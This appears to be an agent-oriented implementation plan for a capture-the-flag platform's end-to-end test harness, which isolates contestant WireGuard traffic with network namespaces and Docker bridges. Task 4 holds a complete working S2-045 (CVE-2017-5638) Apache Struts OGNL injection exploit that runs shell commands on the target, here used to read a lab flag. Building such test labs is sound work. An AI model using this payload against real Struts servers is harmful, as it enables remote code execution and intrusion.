# E2E Contestant Network Isolation Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Isolate the E2E contestant drivers' WireGuard traffic from the host network namespace so contestant-side policy routing (`Table=51820` + `PostUp ip rule`) stops conflicting with the `cyberfield-wg` data plane.

**Architecture:** The reference contestant gets a private network namespace via a `NetworkNamespace` context manager (`ip netns` + veth pair) and runs `wg-quick`, the S2-045 exploit, and diagnostics as subprocesses inside it. The dsh contestant drops `--network host` and reaches the host through Docker's `host.docker.internal` bridge. Both share a pure `rewrite_endpoint` helper to repoint the provisioned `wg0.conf` endpoint away from `127.0.0.1`.

**Tech Stack:** Python 3.12 (pytest, stdlib `ip netns`), Go 1.x (`cmd/cyberfield-wg`), Docker.

**Spec:** `docs/archive/design/e2e-contestant-network-isolation.md`

---

## Task 1: Commit the existing cyberfield-wg iptables cleanup

The uncommitted `cmd/cyberfield-wg/main.go` + `routing_test.go` changes (rule dedup, legacy-rule removal) are orthogonal server-side hygiene and must land as their own commit before any E2E client work.

**Files:**
- Commit: `cmd/cyberfield-wg/main.go`, `cmd/cyberfield-wg/routing_test.go`

- [ ] **Step 1: Verify the Go tests pass**

Run: `go test ./cmd/cyberfield-wg/ -count=1`
Expected: `ok ... cmd/cyberfield-wg`

- [ ] **Step 2: Commit**

```bash
git add cmd/cyberfield-wg/main.go cmd/cyberfield-wg/routing_test.go
git commit -m "$(cat <<'EOF'
fix(wg): dedup iptables rules and remove legacy isolation rule

Idempotent rule insertion on startup so a restart never stacks duplicates,
and startup/sutdown removal of the legacy overlay-to-environment INPUT DROP.

Co-Authored-By: Claude Opus 5 (1M context) <noreply@anthropic.com>
EOF
)"
```

---

## Task 2: `rewrite_endpoint` helper (shared pure function)

**Files:**
- Create: `tests/e2e/harness/wgconf.py`
- Test: `tests/e2e/unit/test_reference.py`

- [ ] **Step 1: Write the failing test**

Create `tests/e2e/unit/test_reference.py` with only the rewrite tests:

```python
from __future__ import annotations

from pathlib import Path

import pytest

from tests.e2e.harness.wgconf import rewrite_endpoint

WG_CONF = (
    "[Interface]\nPrivateKey = aGVsbG9oZWxsb2hlbGxvaGVsbG9oZWxsb2g=\nAddress = 100.64.0.7/32\n\n"
    "[Peer]\nPublicKey = cHVibGljcHVibGljcHVibGljcHVibGljcA==\nAllowedIPs = 10.204.5.0/24\n"
    "Endpoint = 127.0.0.1:51820\n"
)


def test_rewrite_endpoint_changes_only_host(tmp_path: Path) -> None:
    wg = tmp_path / "wg0.conf"
    wg.write_text(WG_CONF, encoding="utf-8")
    rewrite_endpoint(wg, "host.docker.internal")
    text = wg.read_text(encoding="utf-8")
    assert "Endpoint = host.docker.internal:51820" in text
    assert "AllowedIPs = 10.204.5.0/24" in text
    assert "Address = 100.64.0.7/32" in text
    assert "127.0.0.1" not in text


def test_rewrite_endpoint_requires_port(tmp_path: Path) -> None:
    wg = tmp_path / "wg0.conf"
    wg.write_text("[Interface]\n\n[Peer]\nEndpoint = 10.0.0.1\n", encoding="utf-8")
    with pytest.raises(ValueError, match="no port"):
        rewrite_endpoint(wg, "host.docker.internal")
```

- [ ] **Step 2: Run to verify it fails**

Run: `uv run --with pytest --with pyyaml python -m pytest tests/e2e/unit/test_reference.py -v`
Expected: `ModuleNotFoundError: No module named 'tests.e2e.harness.wgconf'`

- [ ] **Step 3: Implement**

Create `tests/e2e/harness/wgconf.py`:

```python
"""WireGuard config rewriting for the E2E contestant drivers.

The provisioned ``wg0.conf`` advertises the data plane endpoint as
``127.0.0.1:<port>`` (``CYBERFIELD_WG_ENDPOINT`` in the E2E compose file). That
address only resolves on the host's own loopback; a contestant running in a
private namespace (reference) or a Docker bridge (dsh) must reach the host by
another address. ``rewrite_endpoint`` rewrites only the host part of the
``Endpoint =`` line, leaving the port and every other directive untouched.
"""

from __future__ import annotations

import re
from pathlib import Path

_ENDPOINT_LINE = re.compile(r"(?m)^Endpoint = (.*)$")


def rewrite_endpoint(wg_conf: Path, host: str) -> Path:
    """Rewrite the ``Endpoint =`` host in ``wg_conf`` in place; returns the path."""
    text = wg_conf.read_text(encoding="utf-8")
    wg_conf.write_text(_rewrite_endpoint(text, host), encoding="utf-8")
    return wg_conf


def _rewrite_endpoint(text: str, host: str) -> str:
    def replace(match: re.Match[str]) -> str:
        hostport = match.group(1)
        _, sep, port = hostport.rpartition(":")
        if not sep:
            raise ValueError(f"wg0.conf endpoint has no port: {hostport!r}")
        return f"Endpoint = {host}:{port}"

    return _ENDPOINT_LINE.sub(replace, text)
```

- [ ] **Step 4: Run to verify it passes**

Run: `uv run --with pytest --with pyyaml python -m pytest tests/e2e/unit/test_reference.py -v`
Expected: `2 passed`

- [ ] **Step 5: Commit**

```bash
git add tests/e2e/harness/wgconf.py tests/e2e/unit/test_reference.py
git commit -m "$(cat <<'EOF'
feat(e2e): add rewrite_endpoint helper for contestant wg0.conf

Co-Authored-By: Claude Opus 5 (1M context) <noreply@anthropic.com>
EOF
)"
```

---

## Task 3: `NetworkNamespace` context manager

**Files:**
- Create: `tests/e2e/harness/netns.py`
- Test: `tests/e2e/unit/test_reference.py` (append)

- [ ] **Step 1: Write the failing test**

Append to `tests/e2e/unit/test_reference.py`:

```python
import subprocess

from tests.e2e.harness.netns import NetworkNamespace


class _FakeRunner:
    def __init__(self) -> None:
        self.calls: list[list[str]] = []

    def __call__(self, command, **kwargs):
        self.calls.append(list(command))
        return subprocess.CompletedProcess(command, 0, "", "")


def test_network_namespace_names_are_unique_and_short() -> None:
    names = {NetworkNamespace(runner=_FakeRunner()).name for _ in range(64)}
    assert len(names) == 64
    assert all(len(name) <= 15 for name in names)


def test_network_namespace_setup_and_run_sequence() -> None:
    fake = _FakeRunner()
    with NetworkNamespace(runner=fake) as ns:
        ns.run(["wg-quick", "up", "wg0.conf"])
    host = [c for c in fake.calls if c[:3] != ["ip", "netns", "exec"]]
    assert host[0][:3] == ["ip", "netns", "add"]
    assert host[1][:2] == ["ip", "link", "add"]
    assert any(c[:3] == ["ip", "addr", "add"] for c in host)
    execd = [c[4:] for c in fake.calls if c[:4] == ["ip", "netns", "exec"]]
    assert ["wg-quick", "up", "wg0.conf"] in execd
    assert any(c[:3] == ["ip", "link", "del"] for c in host)
    assert any(c[:3] == ["ip", "netns", "del"] for c in host)


def test_network_namespace_cleans_up_on_exception() -> None:
    fake = _FakeRunner()
    with pytest.raises(RuntimeError, match="boom"):
        with NetworkNamespace(runner=fake):
            raise RuntimeError("boom")
    host = [c for c in fake.calls if c[:3] != ["ip", "netns", "exec"]]
    assert any(c[:3] == ["ip", "link", "del"] for c in host)
    assert any(c[:3] == ["ip", "netns", "del"] for c in host)
```

- [ ] **Step 2: Run to verify it fails**

Run: `uv run --with pytest --with pyyaml python -m pytest tests/e2e/unit/test_reference.py -v`
Expected: `ModuleNotFoundError: No module named 'tests.e2e.harness.netns'`

- [ ] **Step 3: Implement**

Create `tests/e2e/harness/netns.py`:

```python
"""Independent network namespace for the reference contestant.

A ``NetworkNamespace`` gives the reference contestant a private network stack so
its WireGuard policy routing (``Table = 51820`` + ``PostUp = ip rule …``) lands
in the namespace instead of the host's routing table. A veth pair links the host
to the namespace: the host owns ``169.254.240.1`` and the namespace owns
``169.254.240.2``, with the namespace's default route pointing back at the host.
Every command inside the namespace runs through ``ip netns exec``.
"""

from __future__ import annotations

import secrets
import subprocess

# Link-local /30 the veth pair uses. The host owns .1, the namespace .2. A fixed
# /30 is enough because E2E runs are serial (Stack.start refuses to run next to
# an existing cfwg0).
HOST_IP = "169.254.240.1"
NS_IP = "169.254.240.2"


class NetworkNamespace:
    def __init__(self, *, runner=subprocess.run) -> None:
        token = secrets.token_hex(4)
        self.name = f"cfns-{token}"            # 13 bytes, under the 15-byte IFNAMSIZ-1 limit
        self.host_if = f"cfh{secrets.token_hex(2)}"
        self.ns_if = f"cfp{secrets.token_hex(2)}"
        self.host_ip = HOST_IP
        self._runner = runner

    def _sh(self, command):
        return self._runner(command, check=False, capture_output=True, text=True)

    def run(self, command, **kwargs):
        kwargs.setdefault("check", False)
        kwargs.setdefault("capture_output", True)
        kwargs.setdefault("text", True)
        return self._runner(["ip", "netns", "exec", self.name, *command], **kwargs)

    def __enter__(self) -> "NetworkNamespace":
        try:
            self._sh(["ip", "netns", "add", self.name])
            self._sh(["ip", "link", "add", self.host_if, "type", "veth", "peer", "name", self.ns_if])
            self._sh(["ip", "link", "set", self.ns_if, "netns", self.name])
            self._sh(["ip", "addr", "add", f"{HOST_IP}/30", "dev", self.host_if])
            self._sh(["ip", "link", "set", self.host_if, "up"])
            self.run(["ip", "addr", "add", f"{NS_IP}/30", "dev", self.ns_if])
            self.run(["ip", "link", "set", self.ns_if, "up"])
            self.run(["ip", "link", "set", "lo", "up"])
            self.run(["ip", "route", "add", "default", "via", HOST_IP])
            return self
        except Exception:
            self._cleanup()
            raise

    def __exit__(self, exc_type, exc, tb) -> bool:
        self._cleanup()
        return False

    def _cleanup(self) -> None:
        self._sh(["ip", "link", "del", self.host_if])
        self._sh(["ip", "netns", "del", self.name])
```

- [ ] **Step 4: Run to verify it passes**

Run: `uv run --with pytest --with pyyaml python -m pytest tests/e2e/unit/test_reference.py -v`
Expected: `5 passed`

- [ ] **Step 5: Commit**

```bash
git add tests/e2e/harness/netns.py tests/e2e/unit/test_reference.py
git commit -m "$(cat <<'EOF'
feat(e2e): add NetworkNamespace context manager for reference contestant

Co-Authored-By: Claude Opus 5 (1M context) <noreply@anthropic.com>
EOF
)"
```

---

## Task 4: Self-contained S2-045 exploit script

**Files:**
- Create: `tests/e2e/harness/contestants/s2_045.py`
- Test: `tests/e2e/unit/test_reference.py` (append)

- [ ] **Step 1: Write the failing test**

Append to `tests/e2e/unit/test_reference.py`:

```python
import http.server
import threading

from tests.e2e.harness.contestants.s2_045 import fetch_flag


def test_fetch_flag_extracts_64_hex_flag() -> None:
    flag = "a" * 64

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"output: " + flag.encode() + b" done")

        def log_message(self, *args) -> None:
            pass

    server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        assert fetch_flag("127.0.0.1", server.server_address[1], 5.0) == flag
    finally:
        server.shutdown()


def test_fetch_flag_raises_without_flag() -> None:
    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"no flag here")

        def log_message(self, *args) -> None:
            pass

    server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        with pytest.raises(RuntimeError, match="no 64-hex flag"):
            fetch_flag("127.0.0.1", server.server_address[1], 5.0)
    finally:
        server.shutdown()
```

- [ ] **Step 2: Run to verify it fails**

Run: `uv run --with pytest --with pyyaml python -m pytest tests/e2e/unit/test_reference.py -v`
Expected: `ModuleNotFoundError: No module named 'tests.e2e.harness.contestants.s2_045'`

- [ ] **Step 3: Implement**

Create `tests/e2e/harness/contestants/s2_045.py`:

```python
"""Self-contained S2-045 (CVE-2017-5638) exploit, run inside the contestant
network namespace as a subprocess.

It is dependency-free on purpose: the reference contestant runs it with
``ip netns exec <ns> python <this-file> <host> <port> <timeout>`` so the HTTP
request traverses the namespace's ``wg0`` rather than the host's network stack.
The flag is printed to stdout, which is the subprocess's result channel.
"""

from __future__ import annotations

import http.client
import re
import sys

# The OGNL payload; ``__CMD__`` is replaced at runtime. ``.replace`` (not
# ``.format``) is used because the payload contains ``{``/``}`` map literals
# that must survive untouched.
S2_045_PAYLOAD = (
    "%{(#nike='multipart/form-data')."
    "(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
    "(#_memberAccess?(#_memberAccess=#dm):"
    "((#container=#context['com.opensymphony.xwork2.ActionContext.container'])."
    "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))."
    "(#ognlUtil.getExcludedPackageNames().clear())."
    "(#ognlUtil.getExcludedClasses().clear())."
    "(#context.setMemberAccess(#dm))))."
    "(#cmd='__CMD__')."
    "(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))."
    "(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/sh','-c',#cmd}))."
    "(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true))."
    "(#process=#p.start())."
    "(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))."
    "(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}"
)

_FLAG = re.compile(r"\b[0-9a-fA-F]{64}\b")


def fetch_flag(host: str, port: int, timeout: float) -> str:
    payload = S2_045_PAYLOAD.replace("__CMD__", "cat /flag")
    conn = http.client.HTTPConnection(host, port, timeout=timeout)
    try:
        conn.request("GET", "/", headers={"Content-Type": payload, "User-Agent": "cyberfield-e2e"})
        resp = conn.getresponse()
        body = resp.read().decode(errors="replace")
    finally:
        conn.close()
    match = _FLAG.search(body)
    if match is None:
        raise RuntimeError("S2-045 exploit returned no 64-hex flag")
    return match.group(0)


def main(argv: list[str]) -> int:
    host = argv[1]
    port = int(argv[2])
    timeout = float(argv[3]) if len(argv) > 3 else 30.0
    try:
        print(fetch_flag(host, port, timeout))
    except Exception as exc:  # noqa: BLE001 - a failure is a non-zero exit, not a crash
        print(str(exc), file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
```

- [ ] **Step 4: Run to verify it passes**

Run: `uv run --with pytest --with pyyaml python -m pytest tests/e2e/unit/test_reference.py -v`
Expected: `7 passed`

- [ ] **Step 5: Commit**

```bash
git add tests/e2e/harness/contestants/s2_045.py tests/e2e/unit/test_reference.py
git commit -m "$(cat <<'EOF'
feat(e2e): extract S2-045 exploit into a namespaced subprocess script

Co-Authored-By: Claude Opus 5 (1M context) <noreply@anthropic.com>
EOF
)"
```

---

## Task 5: Refactor `ReferenceContestant` to run inside the namespace

**Files:**
- Modify: `tests/e2e/harness/contestants/reference.py`
- Test: `tests/e2e/unit/test_reference.py` (append)

- [ ] **Step 1: Write the failing test**

Append to `tests/e2e/unit/test_reference.py`:

```python
import sys

from tests.e2e.harness.contestants import reference as reference_module
from tests.e2e.harness.contestants.reference import ReferenceContestant


def test_exploit_runs_wireguard_and_exploit_inside_namespace(tmp_path: Path) -> None:
    wg_conf = tmp_path / "wg0.conf"
    wg_conf.write_text(WG_CONF, encoding="utf-8")
    flag = "f" * 64
    calls: list[list[str]] = []

    def fake_run(command, **kwargs):
        calls.append(list(command))
        if command[:4] == ["ip", "netns", "exec"]:
            inner = command[4:]
            if inner[:2] == ["wg-quick", "up"]:
                return subprocess.CompletedProcess(command, 0, "", "")
            if inner[:2] == ["wg-quick", "down"]:
                return subprocess.CompletedProcess(command, 0, "", "")
            if inner and inner[0] == sys.executable:
                return subprocess.CompletedProcess(command, 0, flag + "\n", "")
            return subprocess.CompletedProcess(command, 0, "", "")
        return subprocess.CompletedProcess(command, 0, "", "")

    contestant = ReferenceContestant(netns_factory=lambda: NetworkNamespace(runner=fake_run))
    assert contestant._exploit(wg_conf) == flag
    assert "Endpoint = 169.254.240.1:51820" in wg_conf.read_text(encoding="utf-8")
    assert any(c[:4] == ["ip", "netns", "exec"] and c[4] == sys.executable for c in calls)


def test_exploit_reports_wireguard_up_failure(tmp_path: Path) -> None:
    wg_conf = tmp_path / "wg0.conf"
    wg_conf.write_text(WG_CONF, encoding="utf-8")

    def fake_run(command, **kwargs):
        if command[:4] == ["ip", "netns", "exec"] and command[4:6] == ["wg-quick", "up"]:
            return subprocess.CompletedProcess(command, 1, "", "wg-quick failed")
        return subprocess.CompletedProcess(command, 0, "", "")

    contestant = ReferenceContestant(netns_factory=lambda: NetworkNamespace(runner=fake_run))
    with pytest.raises(RuntimeError, match="wg-quick up failed"):
        contestant._exploit(wg_conf)
```

- [ ] **Step 2: Run to verify it fails**

Run: `uv run --with pytest --with pyyaml python -m pytest tests/e2e/unit/test_reference.py -v`
Expected: FAIL on `TypeError: ReferenceContestant.__init__() got an unexpected keyword argument 'netns_factory'`

- [ ] **Step 3: Implement**

Replace the entire contents of `tests/e2e/harness/contestants/reference.py` with:

```python
"""Deterministic reference contestant for the L1 Struts2 S2-045 scenario.

This is fixed attack steps, not an API mock: it provisions the package through
the real contestant endpoints, brings up the real WireGuard tunnel inside a
dedicated network namespace, exploits CVE-2017-5638 (S2-045) to read ``/flag``,
and submits through the real submit endpoint with an assignment-scoped
credential. It is the deterministic stand-in for ``e2e-allinone``; ``e2e-dsh``
never falls back to it.
"""

from __future__ import annotations

import subprocess
import sys
from pathlib import Path

from ..api import APIClient, HTTPTransport, cookie_opener
from ..netns import NetworkNamespace
from ..package import prepare_package
from ..report import sanitize
from ..wgconf import rewrite_endpoint
from .base import SolveContext, SolveResult

# The self-contained exploit script run inside the network namespace so the HTTP
# request traverses the namespace's wg0.
S2_045_SCRIPT = Path(__file__).resolve().with_name("s2_045.py")


def derive_target(wg_conf: str, *, port: int = 8080, host_offset: int = 10) -> tuple[str, int]:
    """Derive the L1 web node address from a wg0.conf AllowedIPs /24.

    The scenario's field.sysbox.hcl pins the web node to host offset 10 of the
    team's /24 subnet, so the target is ``<subnet-base>.10:<port>``.
    """
    for line in wg_conf.splitlines():
        stripped = line.strip()
        if not stripped.startswith("AllowedIPs"):
            continue
        for cidr in (c.strip() for c in stripped.split("=", 1)[1].split(",")):
            base, sep, suffix = cidr.partition("/")
            if sep and suffix == "24" and "." in base:
                octets = base.split(".")
                octets[-1] = str(host_offset)
                return ".".join(octets), port
    raise ValueError("wg0.conf has no /24 AllowedIPs to derive a target from")


class ReferenceContestant:
    def __init__(self, *, wg_timeout: float = 30.0, netns_factory=NetworkNamespace) -> None:
        self.wg_timeout = wg_timeout
        self._netns_factory = netns_factory

    def solve(self, context: SolveContext) -> SolveResult:
        try:
            prepared = prepare_package(context.endpoints, context.team_token, context.workspace)
            flag = self._exploit(prepared.wg_conf)
            status, score = self._submit(
                context.endpoints, prepared.agent_token, prepared.assignment_id, flag
            )
            return SolveResult(status=status, score=score)
        except Exception as exc:  # noqa: BLE001 - a solve failure is a result, not a crash
            return SolveResult(status="error", error=sanitize(str(exc)))

    def _exploit(self, wg_conf: Path) -> str:
        target, port = derive_target(wg_conf.read_text(encoding="utf-8"))
        with self._netns_factory() as ns:
            rewrite_endpoint(wg_conf, ns.host_ip)
            up = ns.run(["wg-quick", "up", str(wg_conf)])
            if up.returncode != 0:
                detail = (up.stderr or up.stdout or "wg-quick returned a non-zero status").strip()
                raise RuntimeError(f"wg-quick up failed: {sanitize(detail)}")
            try:
                result = ns.run(
                    [sys.executable, str(S2_045_SCRIPT), target, str(port), str(self.wg_timeout)],
                    timeout=self.wg_timeout + 10,
                )
                if result.returncode != 0:
                    detail = (result.stderr or result.stdout or "exploit returned a non-zero status").strip()
                    raise RuntimeError(
                        f"S2-045 exploit failed: {sanitize(detail)}; "
                        f"wireguard diagnostics: {self._wireguard_diagnostics(ns)}"
                    )
                return result.stdout.strip()
            except subprocess.TimeoutExpired as exc:
                raise RuntimeError(
                    f"target timed out; wireguard diagnostics: {self._wireguard_diagnostics(ns)}"
                ) from exc
            finally:
                ns.run(["wg-quick", "down", str(wg_conf)])

    @staticmethod
    def _wireguard_diagnostics(ns) -> str:
        commands = (["wg", "show"], ["ip", "route", "show", "table", "51820"], ["ip", "rule", "show"])
        parts: list[str] = []
        for command in commands:
            result = ns.run(command)
            parts.append(f"{' '.join(command)}={result.stdout.strip() or result.stderr.strip()}")
        return " | ".join(parts)

    def _submit(self, endpoints, agent_token: str, assignment_id: str, flag: str) -> tuple[str, int]:
        client = APIClient(endpoints.web, HTTPTransport(cookie_opener()))
        result = client.post_bearer(
            f"/v1/contestant/assignments/{assignment_id}/submit", {"flag": flag}, agent_token
        )
        return result.get("status", "unknown"), result.get("awarded_score", 0)
```

- [ ] **Step 4: Run to verify it passes**

Run: `uv run --with pytest --with pyyaml python -m pytest tests/e2e/unit/test_reference.py tests/e2e/unit/test_package.py -v`
Expected: all pass (existing `derive_target` tests in `test_package.py` must still pass)

- [ ] **Step 5: Commit**

```bash
git add tests/e2e/harness/contestants/reference.py tests/e2e/unit/test_reference.py
git commit -m "$(cat <<'EOF'
feat(e2e): run reference contestant inside a network namespace

Co-Authored-By: Claude Opus 5 (1M context) <noreply@anthropic.com>
EOF
)"
```

---

## Task 6: Align dsh contestant with bridge + host.docker.internal

**Files:**
- Modify: `tests/e2e/harness/contestants/dsh.py`
- Test: `tests/e2e/unit/test_dsh_driver.py` (append)

- [ ] **Step 1: Write the failing test**

Append to `tests/e2e/unit/test_dsh_driver.py`:

```python
def test_bridge_url_rewrites_loopback() -> None:
    assert dsh_module._bridge_url("http://127.0.0.1:8080") == "http://host.docker.internal:8080"
    assert dsh_module._bridge_url("http://example.com") == "http://example.com"


def test_docker_run_uses_bridge_not_host(monkeypatch, tmp_path: Path) -> None:
    captured: list[list[str]] = []

    def fake_run(cmd, **kwargs):
        captured.append(list(cmd))
        return subprocess.CompletedProcess(cmd, 0, "", "")

    monkeypatch.setattr(dsh_module.subprocess, "run", fake_run)
    log = tmp_path / "attempt.log"
    log.write_text("", encoding="utf-8")
    dsh_module._docker_run("img", tmp_path, "http://host.docker.internal:8080", "tok", {}, 10.0, log)
    cmd = captured[0]
    assert "--network" not in cmd
    assert cmd[cmd.index("--add-host") + 1] == "host.docker.internal:host-gateway"


def test_solve_rewrites_endpoint_and_api_url(tmp_path: Path) -> None:
    pkg = tmp_path / "package"
    pkg.mkdir()
    (pkg / "wg0.conf").write_text(
        "[Interface]\n\n[Peer]\nAllowedIPs = 10.204.5.0/24\nEndpoint = 127.0.0.1:51820\n",
        encoding="utf-8",
    )
    (pkg / "AGENTS.md").write_text("task\n", encoding="utf-8")
    prep = PreparedPackage("a-1", "team-a", "cf_" + "B" * 43, pkg / "wg0.conf", pkg)

    seen: dict[str, str] = {}

    def run(image, workspace, api_url, agent_token, model_env, timeout, log_path):
        seen["api_url"] = api_url
        seen["wg"] = (workspace / "wg0.conf").read_text(encoding="utf-8")
        return ok()

    driver = DshContestant(
        model_env={"DEEPSEEK_API_KEY": "k"},
        attempts=1,
        prepare=lambda *a, **k: prep,
        run=run,
        verify=lambda *a, **k: {"solved": 1, "score": 100},
    )
    context = SolveContext(
        Endpoints("http://127.0.0.1:8080", "http://sysbox", 1), "cf_team_" + "A" * 43, tmp_path
    )
    result = driver.solve(context)
    assert result.status == "correct"
    assert seen["api_url"] == "http://host.docker.internal:8080"
    assert "Endpoint = host.docker.internal:51820" in seen["wg"]
```

- [ ] **Step 2: Run to verify it fails**

Run: `uv run --with pytest --with pyyaml python -m pytest tests/e2e/unit/test_dsh_driver.py -v`
Expected: FAIL on `AttributeError: module 'tests.e2e.harness.contestants.dsh' has no attribute '_bridge_url'`

- [ ] **Step 3: Implement**

In `tests/e2e/harness/contestants/dsh.py`:

(a) Add import after `from ..package import prepare_package`:

```python
from ..wgconf import rewrite_endpoint
```

(b) Add `_bridge_url` above `_docker_run`:

```python
def _bridge_url(url: str) -> str:
    """Rewrite a loopback URL to the Docker bridge's host gateway address."""
    return url.replace("127.0.0.1", "host.docker.internal")
```

(c) In `_docker_run`, replace the `cmd` list's first line (`"--network", "host",`) with `"--add-host", "host.docker.internal:host-gateway",`:

```python
    cmd = [
        "docker", "run", "--rm",
        "--add-host", "host.docker.internal:host-gateway",
        "--cap-add", "NET_ADMIN", "--device", "/dev/net/tun",
        "-v", f"{workspace}:/workspace",
        "-e", f"CYBERFIELD_API_TOKEN={agent_token}",
        "-e", f"CYBERFIELD_API_URL={api_url}",
    ]
```

(d) In `solve`, rewrite the loop body to add the endpoint rewrite and the bridge URL. Replace:

```python
            for attempt in range(1, self.attempts + 1):
                workspace = context.workspace / f"attempt-{attempt}"
                shutil.copytree(prepared.workspace, workspace)
                log_path = context.workspace / f"attempt-{attempt}.log"
                proc = self._run(
                    self.image,
                    workspace,
                    context.endpoints.web,
                    prepared.agent_token,
                    self.model_env,
                    self.timeout,
                    log_path,
                )
```

with:

```python
            api_url = _bridge_url(context.endpoints.web)
            for attempt in range(1, self.attempts + 1):
                workspace = context.workspace / f"attempt-{attempt}"
                shutil.copytree(prepared.workspace, workspace)
                rewrite_endpoint(workspace / "wg0.conf", "host.docker.internal")
                log_path = context.workspace / f"attempt-{attempt}.log"
                proc = self._run(
                    self.image,
                    workspace,
                    api_url,
                    prepared.agent_token,
                    self.model_env,
                    self.timeout,
                    log_path,
                )
```

- [ ] **Step 4: Run to verify it passes**

Run: `uv run --with pytest --with pyyaml python -m pytest tests/e2e/unit/test_dsh_driver.py -v`
Expected: all pass (existing + 3 new)

- [ ] **Step 5: Commit**

```bash
git add tests/e2e/harness/contestants/dsh.py tests/e2e/unit/test_dsh_driver.py
git commit -m "$(cat <<'EOF'
feat(e2e): isolate dsh contestant on a Docker bridge network

Co-Authored-By: Claude Opus 5 (1M context) <noreply@anthropic.com>
EOF
)"
```

---

## Task 7: Extend preflight checks for `ip` and netns capability

**Files:**
- Modify: `tests/e2e/harness/stack.py`
- Test: `tests/e2e/unit/test_stack.py` (append)

- [ ] **Step 1: Write the failing test**

Append to `tests/e2e/unit/test_stack.py` (add `import subprocess` at the top):

```python
def test_preflight_requires_ip_binary(monkeypatch) -> None:
    monkeypatch.setattr(
        stack_module.shutil, "which", lambda name: None if name == "ip" else f"/usr/bin/{name}"
    )
    monkeypatch.setattr(stack_module.os, "geteuid", lambda: 0)
    monkeypatch.setattr(stack_module.Path, "exists", lambda self: True)
    with pytest.raises(RuntimeError, match="requires ip on the host"):
        stack_module.check_wireguard_prerequisites()


def test_preflight_requires_netns_capability(monkeypatch) -> None:
    monkeypatch.setattr(stack_module.shutil, "which", lambda _: "/usr/bin/x")
    monkeypatch.setattr(stack_module.os, "geteuid", lambda: 0)
    monkeypatch.setattr(stack_module.Path, "exists", lambda self: True)

    def fake_run(cmd, **kwargs):
        if cmd[:3] == ["ip", "netns", "add"]:
            return subprocess.CompletedProcess(cmd, 1, "", "permission denied")
        return subprocess.CompletedProcess(cmd, 0, "", "")

    monkeypatch.setattr(stack_module.subprocess, "run", fake_run)
    with pytest.raises(RuntimeError, match="netns|CAP_NET_ADMIN"):
        stack_module.check_wireguard_prerequisites()
```

- [ ] **Step 2: Run to verify it fails**

Run: `uv run --with pytest --with pyyaml python -m pytest tests/e2e/unit/test_stack.py -v`
Expected: FAIL on `AssertionError` (the new `ip` check raises nothing because it is absent)

- [ ] **Step 3: Implement**

In `tests/e2e/harness/stack.py`, replace `check_wireguard_prerequisites` with:

```python
def check_wireguard_prerequisites() -> None:
    if shutil.which("wg-quick") is None:
        raise RuntimeError("e2e-allinone requires wg-quick on the host")
    if shutil.which("ip") is None:
        raise RuntimeError("e2e-allinone requires ip on the host")
    if not Path("/dev/net/tun").exists():
        raise RuntimeError("e2e-allinone requires /dev/net/tun")
    if os.geteuid() != 0:
        raise RuntimeError("e2e-allinone must run as root with CAP_NET_ADMIN")
    _check_netns_capability()


def _check_netns_capability() -> None:
    """Probe CAP_NET_ADMIN by creating and deleting a throwaway network namespace."""
    name = f"cfprobe-{secrets.token_hex(4)}"
    add = subprocess.run(["ip", "netns", "add", name], check=False, capture_output=True, text=True)
    if add.returncode != 0:
        raise RuntimeError("e2e-allinone requires ip netns and CAP_NET_ADMIN")
    subprocess.run(["ip", "netns", "del", name], check=False, capture_output=True, text=True)
```

- [ ] **Step 4: Run to verify it passes**

Run: `uv run --with pytest --with pyyaml python -m pytest tests/e2e/unit/test_stack.py -v`
Expected: all pass

- [ ] **Step 5: Commit**

```bash
git add tests/e2e/harness/stack.py tests/e2e/unit/test_stack.py
git commit -m "$(cat <<'EOF'
feat(e2e): preflight ip and netns capability for reference isolation

Co-Authored-By: Claude Opus 5 (1M context) <noreply@anthropic.com>
EOF
)"
```

---

## Task 8: Run the full E2E unit suite

- [ ] **Step 1: Run all unit tests**

Run: `uv run --with pytest --with pyyaml python -m pytest tests/e2e/unit -q`
Expected: all pass, no errors

- [ ] **Step 2: Run the Go unit tests**

Run: `go test ./... -count=1`
Expected: `ok` for every package

---

## Task 9: End-to-end verification (`e2e-allinone`)

This requires root, Docker, Sysbox, and a working WireGuard data plane. Run it only when the environment provides those.

- [ ] **Step 1: Confirm no stale host routing rules**

Run: `ip rule show`
Expected: no `iif cfwg0 … lookup main` rule, no leftover `table 51820` rules from a prior run.

- [ ] **Step 2: Run the isolated full-stack E2E**

Run: `make test SUITE=e2e-allinone`
Expected: `1 passed`

- [ ] **Step 3: Optionally run the live E2E (needs E2E_BASE_URL + E2E_TOKEN_FILE)**

Run: `make test SUITE=e2e-live E2E_BASE_URL=... E2E_TOKEN_FILE=...`
Expected: `1 passed`

---

## Self-Review Notes

- **Spec coverage:** reference (`NetworkNamespace`, `rewrite_endpoint`, `s2_045`, `reference.py`) → Tasks 2–5; dsh bridge → Task 6; preflight → Task 7; Go separate commit → Task 1; unit tests → Tasks 2–7; e2e verification → Task 9. All spec sections covered.
- **Type consistency:** `NetworkNamespace.run(cmd, **kwargs)` returns `subprocess.CompletedProcess` (has `.returncode`/`.stdout`/`.stderr`); `rewrite_endpoint(wg_conf: Path, host: str) -> Path`; `fetch_flag(host, port, timeout) -> str`; `ReferenceContestant(netns_factory=...)` and `DshContestant(run=..., prepare=..., verify=...)` injections match the test call sites.
- **No placeholders:** every step carries full code and an exact run command with expected output.
